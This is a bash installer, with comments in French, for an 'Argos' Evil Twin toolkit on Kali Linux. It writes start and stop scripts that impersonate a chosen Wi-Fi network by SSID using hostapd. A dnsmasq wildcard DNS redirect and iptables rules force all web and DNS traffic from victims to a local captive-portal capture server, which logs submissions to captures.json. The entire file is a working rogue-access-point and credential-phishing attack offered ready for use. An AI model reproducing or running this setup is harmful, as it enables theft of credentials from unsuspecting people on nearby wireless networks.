#!/bin/bash

echo "=== Installation Evil Twin Argos ==="

# Créer les dossiers nécessaires
sudo mkdir -p /home/kali/argos/api/templates/custom
sudo mkdir -p /home/kali/argos/captures
sudo mkdir -p /home/kali/argos/logs

# Copier le serveur de capture
sudo cp /tmp/capture_server.py /home/kali/argos/api/capture_server.py
sudo chmod +x /home/kali/argos/api/capture_server.py

# Installer Flask si nécessaire
if ! python3 -c "import flask" 2>/dev/null; then
    echo "Installation de Flask..."
    sudo apt-get update
    sudo apt-get install -y python3-flask
fi

# Créer un script de démarrage Evil Twin complet
cat > /home/kali/argos/start_evil_twin.sh << 'SCRIPT'
#!/bin/bash

SSID="$1"
CHANNEL="${2:-6}"
TEMPLATE="${3:-}"

if [ -z "$SSID" ]; then
    echo "Usage: $0 <SSID> [channel] [template_path]"
    exit 1
fi

echo "=== Démarrage Evil Twin: $SSID (Canal $CHANNEL) ==="

# Arrêter les processus existants sur wlan1
echo "Arrêt des processus existants..."
sudo pkill -f "hostapd.*wlan1" 2>/dev/null
sudo pkill -f "dnsmasq.*wlan1" 2>/dev/null
sudo pkill -f "capture_server.py" 2>/dev/null
sleep 2

# Configurer wlan1
echo "Configuration de wlan1..."
sudo ip link set wlan1 down
sudo ip addr flush dev wlan1
sudo ip link set wlan1 up
sudo iw dev wlan1 set type __ap
sudo ip addr add 192.168.100.1/24 dev wlan1

# Créer config hostapd
cat > /tmp/hostapd_evil.conf << EOF
interface=wlan1
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF

# Créer config dnsmasq
cat > /tmp/dnsmasq_evil.conf << EOF
interface=wlan1
bind-interfaces
listen-address=192.168.100.1
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
log-queries
log-dhcp
EOF

# Configurer iptables pour rediriger vers le portail captif
echo "Configuration iptables..."
sudo iptables -t nat -F PREROUTING 2>/dev/null
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 80 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 443 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p udp --dport 53 -j DNAT --to-destination 192.168.100.1:53

# Activer le forwarding
sudo sysctl -w net.ipv4.ip_forward=1

# Démarrer dnsmasq
echo "Démarrage dnsmasq..."
sudo dnsmasq -C /tmp/dnsmasq_evil.conf -x /tmp/dnsmasq_evil.pid

# Démarrer hostapd
echo "Démarrage hostapd..."
sudo hostapd /tmp/hostapd_evil.conf -B -P /tmp/hostapd_evil.pid

# Attendre que l'interface soit prête
sleep 2

# Démarrer le serveur de capture
echo "Démarrage du serveur de capture..."
export TEMPLATE_PATH="$TEMPLATE"
cd /home/kali/argos/api
sudo -E python3 capture_server.py > /home/kali/argos/logs/capture.log 2>&1 &
echo $! > /tmp/capture_server.pid

echo "=== Evil Twin '$SSID' actif ==="
echo "Interface: wlan1"
echo "IP: 192.168.100.1"
echo "Canal: $CHANNEL"
echo "Captures: /home/kali/argos/captures/captures.json"
echo ""
echo "Pour arrêter: sudo /home/kali/argos/stop_evil_twin.sh"
SCRIPT

# Créer un script d'arrêt
cat > /home/kali/argos/stop_evil_twin.sh << 'STOP'
#!/bin/bash

echo "=== Arrêt Evil Twin ==="

# Arrêter les processus
sudo pkill -f "hostapd.*wlan1" 2>/dev/null
sudo pkill -f "dnsmasq.*wlan1" 2>/dev/null
sudo pkill -f "capture_server.py" 2>/dev/null

if [ -f /tmp/hostapd_evil.pid ]; then
    sudo kill $(cat /tmp/hostapd_evil.pid) 2>/dev/null
    rm /tmp/hostapd_evil.pid
fi

if [ -f /tmp/dnsmasq_evil.pid ]; then
    sudo kill $(cat /tmp/dnsmasq_evil.pid) 2>/dev/null
    rm /tmp/dnsmasq_evil.pid
fi

if [ -f /tmp/capture_server.pid ]; then
    sudo kill $(cat /tmp/capture_server.pid) 2>/dev/null
    rm /tmp/capture_server.pid
fi

# Nettoyer iptables
sudo iptables -t nat -F PREROUTING 2>/dev/null

# Désactiver l'interface
sudo ip link set wlan1 down

echo "Evil Twin arrêté"
STOP

# Rendre les scripts exécutables
sudo chmod +x /home/kali/argos/start_evil_twin.sh
sudo chmod +x /home/kali/argos/stop_evil_twin.sh
sudo chown -R kali:kali /home/kali/argos

echo "=== Installation terminée ==="
echo ""
echo "Utilisation:"
echo "  Démarrer: /home/kali/argos/start_evil_twin.sh <SSID> [channel]"
echo "  Arrêter:  /home/kali/argos/stop_evil_twin.sh"
echo ""
echo "Les captures sont sauvegardées dans:"
echo "  /home/kali/argos/captures/captures.json"